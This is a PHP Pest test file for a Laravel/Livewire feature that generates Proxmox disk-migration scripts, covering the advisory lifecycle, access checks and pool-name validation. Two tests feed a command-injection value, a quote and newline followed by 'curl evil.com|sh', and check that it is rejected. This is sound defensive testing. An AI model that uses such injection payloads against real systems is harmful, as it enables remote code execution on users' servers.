<?php

use App\Enums\AuditAction;
use App\Enums\AuditResult;
use App\Enums\DataNature;
use App\Enums\DiskLayoutAdvisoryStatus;
use App\Enums\ProxmoxGuestType;
use App\Enums\Tier;
use App\Models\Classification;
use App\Models\DiskLayoutAdvisory;
use App\Models\HostFact;
use App\Models\Server;
use App\Models\StorageItem;
use App\Models\User;
use Carbon\Carbon;
use Livewire\Livewire;

/**
 * Proxmox VM fixture: sda system disk (512G), sda1 mounted at /.
 * The cache volume lives at /var/lib/docker/cache on sda — the same disk
 * vzdump backs up.
 */
function makeAdvisoryUiHostFixture(): array
{
    return [
        'disk_layout' => [
            'lsblk' => [
                ['name' => 'sda', 'size' => '512G', 'type' => 'disk', 'children' => [
                    ['name' => 'sda1', 'size' => '512G', 'type' => 'part'],
                ]],
            ],
            'findmnt' => [
                ['target' => '/', 'source' => '/dev/sda1', 'fstype' => 'ext4', 'children' => [
                    ['target' => '/var/lib/docker', 'source' => '/dev/sda1', 'fstype' => 'ext4'],
                ]],
            ],
        ],
    ];
}

function makeAdvisoryUiServer(array $overrides = []): array
{
    $user = User::factory()->create();
    $server = Server::factory()->create(['user_id' => $user->id]);

    $pools = $overrides['proxmox_storage_pools'] ?? ['local-zfs'];

    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
        'proxmox_storage_pools' => $pools,
        ...makeAdvisoryUiHostFixture(),
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'name' => 'jellyfin_cache',
        'host_path' => '/var/lib/docker/cache',
        'mount_path' => '/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
        'tier' => Tier::CONFIDENT,
    ]);

    return ['user' => $user, 'server' => $server, 'hostFact' => $hostFact, 'item' => $item];
}

it('creates a DETECTED advisory on load for an escalated path and shows the banner', function (): void {
    $f = makeAdvisoryUiServer();

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('Disk layout advisories')
        ->assertSee('jellyfin_cache')
        ->assertSee('1 item on the vzdump disk');

    expect(DiskLayoutAdvisory::where('storage_item_id', $f['item']->id)->exists())->toBeTrue()
        ->and(DiskLayoutAdvisory::where('storage_item_id', $f['item']->id)->first()->status)->toBe(DiskLayoutAdvisoryStatus::DETECTED);
});

it('does not show the advisory section for a non-Proxmox host', function (): void {
    $user = User::factory()->create();
    $server = Server::factory()->create(['user_id' => $user->id]);

    HostFact::factory()->create([
        'server_id' => $server->id,
        'is_proxmox_guest' => false,
        'disk_layout' => makeAdvisoryUiHostFixture()['disk_layout'],
    ]);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'host_path' => '/var/lib/docker/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
        'tier' => Tier::CONFIDENT,
    ]);

    $this->actingAs($user)
        ->get(route('servers.show', $server))
        ->assertOk()
        ->assertDontSee('Disk layout advisories');

    expect(DiskLayoutAdvisory::where('storage_item_id', $item->id)->count())->toBe(0);
});

it('generates the migration scripts and transitions to SCRIPT_GENERATED', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->set('selectedPool.'.$advisory->id, 'local-zfs')
        ->call('generateScript', $advisory->id)
        ->assertHasNoErrors();

    $advisory->refresh();

    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::SCRIPT_GENERATED)
        ->and($advisory->host_script_content)->toContain('local-zfs')
        ->and($advisory->guest_script_content)->not->toBeNull()
        ->and($advisory->generated_at)->not->toBeNull();
});

it('does not regenerate scripts for an already-generated advisory via generateScript', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'script_content' => 'original content',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('generateScript', $advisory->id);

    expect($advisory->refresh()->script_content)->toBe('original content');
});

it('confirms the run and transitions to USER_CONFIRMED_RUN', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'script_content' => '#!/usr/bin/env bash',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('confirmRun', $advisory->id)
        ->assertHasNoErrors()
        ->assertDispatched('modal-close', name: "confirm-run-{$advisory->id}");

    $advisory->refresh();

    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::USER_CONFIRMED_RUN)
        ->and($advisory->confirmed_run_at)->not->toBeNull();

    // Assert audit log entry
    $this->assertDatabaseHas('audit_logs', [
        'user_id' => $f['user']->id,
        'action' => AuditAction::ADVISORY_CONFIRM_RUN->value,
        'resource_type' => 'App\Models\DiskLayoutAdvisory',
        'resource_id' => $advisory->id,
        'resource_label' => $f['item']->name,
        'result' => AuditResult::SUCCESS->value,
    ]);
});

it('cannot confirm a run before scripts are generated', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('confirmRun', $advisory->id);

    expect(DiskLayoutAdvisory::find($advisory->id)->status)->toBe(DiskLayoutAdvisoryStatus::DETECTED);
});

it('renders the lifecycle stepper across the advisory states', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'script_content' => '#!/usr/bin/env bash',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('Detected')
        ->assertSee('Script generated')
        ->assertSee('Confirmed run')
        ->assertSee('Restore verified')
        ->assertSeeText('I\'ve run this');
});

it('renders the advisory stepper scroll wrapper with keyboard access attributes', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'script_content' => '#!/usr/bin/env bash',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user']);

    $response = $this->get(route('servers.show', $f['server']))
        ->assertOk();

    $html = $response->getContent();

    expect($html)->toContain('data-test="advisory-stepper-scroll"')
        ->and($html)->toContain('tabindex="0"')
        ->and($html)->toContain('role="region"')
        ->and($html)->toContain('aria-label="Advisory lifecycle"')
        ->and($html)->toContain('focus-visible:ring-2')
        ->and($html)->toContain('Detected')
        ->and($html)->toContain('Script generated')
        ->and($html)->toContain('Confirmed run')
        ->and($html)->toContain('Restore verified');
});
it('a non-owner gets a 403 and cannot generate scripts for another users advisory', function (): void {
    $f = makeAdvisoryUiServer();
    $otherUser = User::factory()->create();

    $this->actingAs($otherUser)
        ->get(route('servers.show', $f['server']))
        ->assertForbidden();
});

it('DETECTED advisory with pools shows select and enabled generate button', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs', 'tank']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('storage-pool-'.$advisory->id)
        ->assertSee('Generate migration script')
        ->assertSee('local-zfs')
        ->assertSee('tank');
});

it('DETECTED advisory with empty pools shows free-text input and disabled generate button', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => []]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('storage-pool-input-'.$advisory->id)
        ->assertSee('Enter the zfs or lvm pool name on which we can create new volume here')
        ->assertSee('Generate migration script')
        ->assertDontSee('local-zfs')
        ->assertDontSee('storage-pool-'.$advisory->id); // no select element when pools empty
});

it('generateScript refuses when pool is empty for DETECTED advisory with no autodetected pools', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => []]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
        'script_content' => null,
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('generateScript', $advisory->id)
        ->assertHasNoErrors(); // toast shown, no state change

    $advisory->refresh();
    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::DETECTED)
        ->and($advisory->script_content)->toBeNull();
});

it('generateScript succeeds when pool is typed for DETECTED advisory with no autodetected pools', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => []]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->set('selectedPool.'.$advisory->id, 'tank')
        ->call('generateScript', $advisory->id)
        ->assertHasNoErrors();

    $advisory->refresh();
    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::SCRIPT_GENERATED)
        ->and($advisory->host_script_content)->toContain('tank')
        ->and($advisory->host_script_content)->not->toContain('local-zfs')
        ->and($advisory->host_script_content)->not->toContain('local-lvm');
});

it('defaultPoolSelections keys by advisory id not storage item id', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'id' => 4242, // distinct from the storage item id so keying is unambiguous
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('wire:model="selectedPool.4242"', false) // keyed by advisory id
        ->assertDontSee('wire:model="selectedPool.'.$f['item']->id.'"', false); // NOT keyed by storage item id
});

it('SCRIPT_GENERATED advisory renders pool control and regenerate button', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs', 'tank']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'script_content' => '#!/usr/bin/env bash\noriginal content',
        'host_script_content' => '#!/usr/bin/env bash\nhost content',
        'guest_script_content' => '#!/usr/bin/env bash\nguest content',
        'host_confirmed_at' => now(),
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('storage-pool-'.$advisory->id)
        ->assertSee('regenerate-script-'.$advisory->id)
        ->assertSee('Regenerate script')
        ->assertSee('copy-host-script-'.$advisory->id)
        ->assertSee('confirm-run-trigger-'.$advisory->id);
});

it('SCRIPT_GENERATED advisory with empty pools shows free-text input and regenerate button', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => []]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'script_content' => '#!/usr/bin/env bash\noriginal content',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('storage-pool-input-'.$advisory->id)
        ->assertSee('regenerate-script-'.$advisory->id)
        ->assertDontSee('local-zfs')
        ->assertDontSee('storage-pool-'.$advisory->id); // no select element when pools empty
});

it('regenerateScript overwrites split script columns with new pool and refreshes generated_at', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs', 'tank']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'host_script_content' => '#!/usr/bin/env bash\noriginal content with local-zfs',
        'guest_script_content' => '#!/usr/bin/env bash\nguest original',
        'generated_at' => now()->subHour(),
    ]);

    $originalGeneratedAt = $advisory->generated_at;

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->set('selectedPool.'.$advisory->id, 'tank')
        ->call('regenerateScript', $advisory->id)
        ->assertHasNoErrors();

    $advisory->refresh();
    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::SCRIPT_GENERATED)
        ->and($advisory->host_script_content)->toContain('tank')
        ->and($advisory->host_script_content)->not->toContain('local-zfs')
        ->and($advisory->host_script_content)->not->toMatch('/\\\\u[0-9a-fA-F]{4}/') // no literal \u escapes
        ->and($advisory->guest_script_content)->toContain('Run this inside the VM')
        ->and($advisory->guest_script_content)->toContain('/mnt/cache')
        ->and($advisory->generated_at)->not->toBe($originalGeneratedAt)
        ->and($advisory->generated_at->gt($originalGeneratedAt))->toBeTrue();

    // Assert audit log entry
    $this->assertDatabaseHas('audit_logs', [
        'user_id' => $f['user']->id,
        'action' => AuditAction::ADVISORY_REGENERATE->value,
        'resource_type' => 'App\Models\DiskLayoutAdvisory',
        'resource_id' => $advisory->id,
        'resource_label' => $f['item']->name,
        'result' => AuditResult::SUCCESS->value,
    ]);
});

it('regenerateScript refuses for DETECTED advisory', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('regenerateScript', $advisory->id);

    $advisory->refresh();
    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::DETECTED);
});

it('regenerateScript refuses for USER_CONFIRMED_RUN advisory', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::USER_CONFIRMED_RUN,
        'script_content' => '#!/usr/bin/env bash',
        'generated_at' => now(),
        'confirmed_run_at' => now(),
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('regenerateScript', $advisory->id);

    $advisory->refresh();
    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::USER_CONFIRMED_RUN);
});

it('generateScript still refuses once leaving DETECTED', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'script_content' => '#!/usr/bin/env bash',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('generateScript', $advisory->id);

    $advisory->refresh();
    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::SCRIPT_GENERATED);
});

it('SCRIPT_GENERATED card contains copy control with data-test', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'script_content' => '#!/usr/bin/env bash',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('copy-host-script-'.$advisory->id)
        ->assertSee('copy-guest-script-'.$advisory->id);
});

it('STALE advisory shows no regenerate control', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::STALE,
        'script_content' => '#!/usr/bin/env bash',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertDontSee('regenerate-script-'.$advisory->id);
});

it('SCRIPT_GENERATED advisory renders split host/guest cards before host confirmation', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'host_script_content' => "host: zpool create tank\n",
        'guest_script_content' => "guest: mkfs + mount\n",
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('Host script — run on the Proxmox host (PVE)')
        ->assertSee('Guest script — run inside the VM/LXC')
        ->assertSee('confirm-host-'.$advisory->id)
        ->assertSee('Guest script locked')
        ->assertDontSee('confirm-run-trigger-'.$advisory->id)  // guest step gated until host confirmed
        ->assertSee('opacity-50');  // guest card visually disabled pre-confirmation
});

it('confirmHostRun sets host_confirmed_at and unlocks the guest step', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'host_script_content' => "host: zpool create tank\n",
        'guest_script_content' => "guest: mkfs + mount\n",
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('confirmHostRun', $advisory->id)
        ->assertHasNoErrors();

    expect($advisory->refresh()->host_confirmed_at)->not->toBeNull();

    $this->get(route('servers.show', $f['server']))
        ->assertOk()
        ->assertSee('Host step confirmed')
        ->assertSee('confirm-run-trigger-'.$advisory->id)
        ->assertDontSee('confirm-host-'.$advisory->id)
        ->assertDontSee('Guest script locked');
});

it('confirmHostRun refuses for a non-SCRIPT_GENERATED advisory', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::USER_CONFIRMED_RUN,
        'host_script_content' => "host: zpool create tank\n",
        'guest_script_content' => "guest: mkfs + mount\n",
        'generated_at' => now(),
        'confirmed_run_at' => now(),
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('confirmHostRun', $advisory->id)
        ->assertHasNoErrors();

    expect($advisory->refresh()->host_confirmed_at)->toBeNull();
});

it('confirmHostRun is idempotent once confirmed', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'host_script_content' => "host: zpool create tank\n",
        'guest_script_content' => "guest: mkfs + mount\n",
        'generated_at' => now(),
        'host_confirmed_at' => now()->subMinute(),
    ]);

    $firstConfirmedAt = $advisory->host_confirmed_at;

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('confirmHostRun', $advisory->id)
        ->assertHasNoErrors();

    expect($advisory->refresh()->host_confirmed_at->eq($firstConfirmedAt))->toBeTrue();
});

it('confirmRun still requires scripts and completes after host confirmation', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'host_script_content' => "host: zpool create tank\n",
        'guest_script_content' => "guest: mkfs + mount\n",
        'generated_at' => now(),
        'host_confirmed_at' => now(),
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('confirmRun', $advisory->id)
        ->assertHasNoErrors();

    expect($advisory->refresh()->status)->toBe(DiskLayoutAdvisoryStatus::USER_CONFIRMED_RUN)
        ->and($advisory->confirmed_run_at)->not->toBeNull();
});

it('a non-owner cannot confirm the host run on another user advisory', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs']]);
    $otherUser = User::factory()->create();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'host_script_content' => "host: zpool create tank\n",
        'guest_script_content' => "guest: mkfs + mount\n",
        'generated_at' => now(),
    ]);

    $this->actingAs($otherUser)
        ->get(route('servers.show', $f['server']))
        ->assertForbidden();

    expect($advisory->refresh()->host_confirmed_at)->toBeNull();
});

it('generateScript rejects invalid pool name with shell metacharacters', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => []]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->set('selectedPool.'.$advisory->id, "local-lvm'\ncurl evil.com|sh")
        ->call('generateScript', $advisory->id)
        ->assertHasNoErrors();

    $advisory->refresh();
    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::DETECTED)
        ->and($advisory->host_script_content)->toBeNull();
});

it('generateScript rejects pool name starting with invalid character', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => []]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::DETECTED,
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->set('selectedPool.'.$advisory->id, '-invalid-pool')
        ->call('generateScript', $advisory->id)
        ->assertHasNoErrors();

    $advisory->refresh();
    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::DETECTED)
        ->and($advisory->host_script_content)->toBeNull();
});

it('generateScript accepts valid pool names with dots, dashes, slashes, and underscores', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => []]);

    $this->actingAs($f['user']);

    $validPools = ['local-zfs', 'local-lvm', 'tank', 'pool_1', 'pool.name', 'pool-name', 'pool/subpool'];

    foreach ($validPools as $pool) {
        $advisory = DiskLayoutAdvisory::factory()->create([
            'storage_item_id' => $f['item']->id,
            'proxmox_guest_type' => ProxmoxGuestType::VM,
            'status' => DiskLayoutAdvisoryStatus::DETECTED,
        ]);

        Livewire::test('pages::servers.show', ['server' => $f['server']])
            ->set('selectedPool.'.$advisory->id, $pool)
            ->call('generateScript', $advisory->id)
            ->assertHasNoErrors();

        $advisory->refresh();
        expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::SCRIPT_GENERATED)
            ->and($advisory->host_script_content)->toContain($pool);
    }
});

it('regenerateScript rejects invalid pool name with shell metacharacters', function (): void {
    $f = makeAdvisoryUiServer(['proxmox_storage_pools' => ['local-zfs']]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'host_script_content' => '#!/usr/bin/env bash\noriginal content with local-zfs',
        'guest_script_content' => '#!/usr/bin/env bash\nguest original',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->set('selectedPool.'.$advisory->id, "local-lvm'\ncurl evil.com|sh")
        ->call('regenerateScript', $advisory->id)
        ->assertHasNoErrors();

    $advisory->refresh();
    expect($advisory->host_script_content)->toContain('local-zfs')
        ->and($advisory->host_script_content)->not->toContain('curl evil.com');
});

it('marks an advisory at USER_CONFIRMED_RUN as STALE when its item no longer meets the escalation condition', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::USER_CONFIRMED_RUN,
        'confirmed_run_at' => now(),
    ]);

    Classification::factory()->create([
        'storage_item_id' => $f['item']->id,
        'data_nature' => DataNature::PERSISTENT,
        'tier' => Tier::CONFIDENT,
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk();

    expect($advisory->refresh()->status)->toBe(DiskLayoutAdvisoryStatus::STALE);
});

it('marks an advisory as STALE when the latest host fact is not a proxmox guest', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::USER_CONFIRMED_RUN,
        'confirmed_run_at' => now(),
    ]);

    $f['hostFact']->update(['is_proxmox_guest' => false]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk();

    expect($advisory->refresh()->status)->toBe(DiskLayoutAdvisoryStatus::STALE);
});

it('keeps an advisory status when its item still meets the escalation condition', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::USER_CONFIRMED_RUN,
        'confirmed_run_at' => now(),
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk();

    expect($advisory->refresh()->status)->toBe(DiskLayoutAdvisoryStatus::USER_CONFIRMED_RUN);
});

it('reopens a stale advisory to DETECTED when its item is escalated again', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::STALE,
        'host_script_content' => '#!/usr/bin/env bash\nhost',
        'guest_script_content' => '#!/usr/bin/env bash\nguest',
        'host_confirmed_at' => now()->subMinute(),
        'confirmed_run_at' => now()->subMinute(),
        'generated_at' => now()->subHour(),
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk();

    $advisory->refresh();

    expect($advisory->status)->toBe(DiskLayoutAdvisoryStatus::DETECTED)
        ->and($advisory->host_script_content)->toBe('#!/usr/bin/env bash\nhost')
        ->and($advisory->guest_script_content)->toBe('#!/usr/bin/env bash\nguest')
        ->and($advisory->host_confirmed_at)->not->toBeNull()
        ->and($advisory->confirmed_run_at)->not->toBeNull();
});

it('keeps a stale advisory STALE when its item remains unescalated', function (): void {
    $f = makeAdvisoryUiServer();

    Classification::factory()->create([
        'storage_item_id' => $f['item']->id,
        'data_nature' => DataNature::PERSISTENT,
        'tier' => Tier::CONFIDENT,
    ]);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::STALE,
    ]);

    $this->actingAs($f['user'])
        ->get(route('servers.show', $f['server']))
        ->assertOk();

    expect($advisory->refresh()->status)->toBe(DiskLayoutAdvisoryStatus::STALE);
});

it('keeps the advisory section readable and scrollable on small screens', function (): void {
    $f = makeAdvisoryUiServer();

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'host_script_content' => "host: zpool create tank\n",
